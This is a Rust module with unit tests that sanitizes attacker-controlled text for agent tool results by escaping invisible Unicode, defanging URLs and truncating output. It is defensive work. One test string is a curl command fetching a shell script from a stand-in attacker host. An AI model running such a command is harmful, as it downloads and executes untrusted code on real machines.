//! Rendering of attacker-controlled text.
//!
//! Every string the API returns that is not a validated identifier, address, timestamp or
//! enumeration value goes through [`untrusted`] before it reaches a tool result. The output is
//! an [`Untrusted`] object whose only text-bearing key is `untrusted_text` (or `untrusted_hex`),
//! so a reader always knows that the value was captured from an attacker.
//!
//! What the rendering guarantees, whatever the input:
//!
//! * no control character (C0, DEL, C1), no format character (bidirectional controls,
//!   zero-width characters, the Unicode tag block, soft hyphen…), no line or paragraph separator,
//!   no private-use or unassigned code point, no space other than U+0020, no variation selector
//!   and no invisible filler survives: each becomes the visible ASCII sequence `\u{XXXX}`;
//! * a backslash becomes `\\`, so an escape sequence in the output can only come from escaping;
//! * URL schemes are defanged (`http://x` becomes `hxxp[://]x`), so the text holds no link;
//! * the rendering is at most `max_chars` characters, cut between escape units, and the
//!   original length in bytes and characters is stated;
//! * text that is mostly non-printable is returned as bounded lowercase hex instead.

use serde::Serialize;
use unicode_general_category::{GeneralCategory, get_general_category};

/// How untrusted text is rendered.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct TextPolicy {
    /// Most characters of rendered text (escape sequences count in full).
    pub max_chars: usize,
    /// Most original bytes shown in hex form.
    pub max_hex_bytes: usize,
}

impl Default for TextPolicy {
    fn default() -> Self {
        Self {
            max_chars: 200,
            max_hex_bytes: 64,
        }
    }
}

/// An attacker-controlled value, rendered safely.
///
/// Exactly one of `untrusted_text` and `untrusted_hex` is present.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Untrusted {
    /// The value with escapes and defanging applied, possibly truncated.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub untrusted_text: Option<String>,
    /// The value's UTF-8 bytes in lowercase hex, possibly truncated (mostly non-printable input).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub untrusted_hex: Option<String>,
    /// Length of the original value in bytes.
    pub original_bytes: usize,
    /// Length of the original value in characters.
    pub original_chars: usize,
    /// The rendering is shorter than the original.
    pub truncated: bool,
    /// Characters were escaped or links defanged: the text is not verbatim.
    pub altered: bool,
}

/// True for a character that must never appear raw in a result.
pub fn needs_escape(c: char) -> bool {
    if c == ' ' {
        return false;
    }
    match get_general_category(c) {
        GeneralCategory::Control
        | GeneralCategory::Format
        | GeneralCategory::LineSeparator
        | GeneralCategory::ParagraphSeparator
        | GeneralCategory::SpaceSeparator
        | GeneralCategory::PrivateUse
        | GeneralCategory::Surrogate
        | GeneralCategory::Unassigned => true,
        _ => is_invisible_extra(c),
    }
}

/// Invisible or data-smuggling characters outside the categories above.
fn is_invisible_extra(c: char) -> bool {
    matches!(
        c,
        '\u{034F}'                     // combining grapheme joiner
            | '\u{115F}' | '\u{1160}'  // Hangul fillers
            | '\u{17B4}' | '\u{17B5}'  // Khmer inherent vowels
            | '\u{180B}'..='\u{180F}'  // Mongolian variation selectors
            | '\u{2800}'               // braille blank
            | '\u{3164}' | '\u{FFA0}'  // Hangul fillers
            | '\u{FE00}'..='\u{FE0F}'  // variation selectors
            | '\u{E0100}'..='\u{E01EF}' // variation selectors supplement
            | '\u{FFF9}'..='\u{FFFC}' // interlinear annotation, object replacement
    )
}

/// Renders an attacker-controlled string.
pub fn untrusted(s: &str, policy: &TextPolicy) -> Untrusted {
    let max_chars = policy.max_chars.max(16);
    let original_bytes = s.len();
    let original_chars = s.chars().count();

    // Decide on the hex form from a bounded prefix.
    let probe = s.chars().take(max_chars.saturating_mul(4));
    let (mut seen, mut hidden) = (0usize, 0usize);
    for c in probe {
        seen = seen.saturating_add(1);
        if needs_escape(c) && c != '\t' && c != '\n' && c != '\r' {
            hidden = hidden.saturating_add(1);
        }
    }
    if seen >= 8 && hidden.saturating_mul(4) > seen {
        let take = policy.max_hex_bytes.max(8).min(s.len());
        let bytes = s.as_bytes().get(..take).unwrap_or_default();
        return Untrusted {
            untrusted_text: None,
            untrusted_hex: Some(hex::encode(bytes)),
            original_bytes,
            original_chars,
            truncated: take < s.len(),
            altered: true,
        };
    }

    let chars: Vec<char> = s.chars().take(max_chars.saturating_add(8)).collect();
    let mut out = String::with_capacity(max_chars.min(s.len().saturating_add(16)));
    let mut out_chars = 0usize;
    let mut altered = false;
    let mut truncated = false;
    let mut i = 0usize;
    let mut unit = String::with_capacity(16);
    while let Some(&c) = chars.get(i) {
        unit.clear();
        let consumed;
        if needs_escape(c) {
            unit.push_str(&format!("\\u{{{:x}}}", u32::from(c)));
            consumed = 1;
            altered = true;
        } else if c == '\\' {
            unit.push_str("\\\\");
            consumed = 1;
            altered = true;
        } else if c == ':' && next_is(&chars, i.saturating_add(1), "//") {
            unit.push_str("[://]");
            consumed = 3;
            altered = true;
        } else if let Some(rep) = scheme_defang(&chars, i) {
            unit.push_str(rep);
            consumed = rep.len();
            altered = true;
        } else {
            unit.push(c);
            consumed = 1;
        }
        let unit_chars = unit.chars().count();
        if out_chars.saturating_add(unit_chars) > max_chars {
            truncated = true;
            break;
        }
        out.push_str(&unit);
        out_chars = out_chars.saturating_add(unit_chars);
        i = i.saturating_add(consumed);
    }
    if i < original_chars {
        truncated = true;
    }
    Untrusted {
        untrusted_text: Some(out),
        untrusted_hex: None,
        original_bytes,
        original_chars,
        truncated,
        altered,
    }
}

/// True when `chars[at..]` starts with `pat` (ASCII, case-insensitive).
fn next_is(chars: &[char], at: usize, pat: &str) -> bool {
    pat.chars().enumerate().all(|(k, p)| {
        at.checked_add(k)
            .and_then(|j| chars.get(j))
            .is_some_and(|c| c.eq_ignore_ascii_case(&p))
    })
}

/// Replacement for a URL scheme starting at `chars[i]` (`http`, `https`, `ftp` before `://`).
fn scheme_defang(chars: &[char], i: usize) -> Option<&'static str> {
    if i > 0
        && chars
            .get(i.saturating_sub(1))
            .is_some_and(|c| c.is_ascii_alphanumeric())
    {
        return None;
    }
    if next_is(chars, i, "https://") || next_is(chars, i, "http://") {
        Some("hxxp")
    } else if next_is(chars, i, "ftp://") {
        Some("fxp")
    } else {
        None
    }
}

/// True when `s` contains no character that [`needs_escape`] (used by tests and assertions).
pub fn is_clean(s: &str) -> bool {
    !s.chars().any(needs_escape)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn text(s: &str) -> String {
        untrusted(s, &TextPolicy::default())
            .untrusted_text
            .unwrap_or_default()
    }

    #[test]
    fn plain_text_is_kept() {
        let u = untrusted("GET /index.html", &TextPolicy::default());
        assert_eq!(u.untrusted_text.as_deref(), Some("GET /index.html"));
        assert!(!u.altered);
        assert!(!u.truncated);
        assert_eq!(u.original_bytes, 15);
    }

    #[test]
    fn controls_and_invisibles_are_escaped() {
        assert_eq!(text("a\u{1b}[31mb"), "a\\u{1b}[31mb");
        assert_eq!(text("x\u{202e}y"), "x\\u{202e}y");
        assert_eq!(text("x\u{200b}y"), "x\\u{200b}y");
        assert_eq!(text("x\u{e0041}y"), "x\\u{e0041}y");
        assert_eq!(text("x\u{a0}y"), "x\\u{a0}y");
        assert_eq!(text("x\u{85}y"), "x\\u{85}y");
        assert_eq!(text("x\u{fe0f}y"), "x\\u{fe0f}y");
        assert_eq!(text("a\\u{1b}"), "a\\\\u{1b}");
    }

    #[test]
    fn links_are_defanged() {
        assert_eq!(
            text("curl https://evil.example/x.sh"),
            "curl hxxps[://]evil.example/x.sh"
        );
        assert_eq!(text("HTTP://a.example"), "hxxp[://]a.example");
        assert_eq!(text("ftp://a.example"), "fxp[://]a.example");
        assert_eq!(text("gopher://a.example"), "gopher[://]a.example");
        assert_eq!(text("xhttp://a"), "xhttp[://]a");
    }

    #[test]
    fn truncation_states_length_and_keeps_units_whole() {
        let p = TextPolicy {
            max_chars: 20,
            max_hex_bytes: 8,
        };
        let s = format!("{}\u{1b}{}", "a".repeat(15), "b".repeat(100));
        let u = untrusted(&s, &p);
        let t = u.untrusted_text.unwrap_or_default();
        assert!(t.chars().count() <= 20);
        assert_eq!(t, "a".repeat(15));
        assert!(u.truncated);
        assert_eq!(u.original_chars, 116);
    }

    #[test]
    fn binary_becomes_hex() {
        let s: String = (0u8..32).map(char::from).collect();
        let u = untrusted(&s, &TextPolicy::default());
        assert!(u.untrusted_text.is_none());
        let h = u.untrusted_hex.unwrap_or_default();
        assert!(h.starts_with("000102"));
        assert!(h.len() <= 128);
        assert!(!u.truncated);
    }
}
